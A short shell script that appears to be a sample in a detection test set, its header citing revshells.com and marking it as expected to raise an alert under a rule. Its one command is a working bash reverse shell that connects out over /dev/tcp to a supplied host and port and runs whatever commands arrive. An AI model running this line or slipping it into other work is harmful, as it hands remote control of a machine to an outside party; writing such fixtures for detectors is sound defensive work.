#!/bin/sh
# @file bash-read-line.sh
# @brief Bash reads lines from the connection through cat and runs each one with its output on the connection.
# @author Santiago Caicedo
#
# source: revshells.com, Bash read line
# mode: reverse-tcp
# needs: bash
# expect: alert
# rule: R1
# severity: medium

exec bash -c "exec 5<>/dev/tcp/$1/$2;cat <&5 | while read line; do \$line 2>&5 >&5; done"
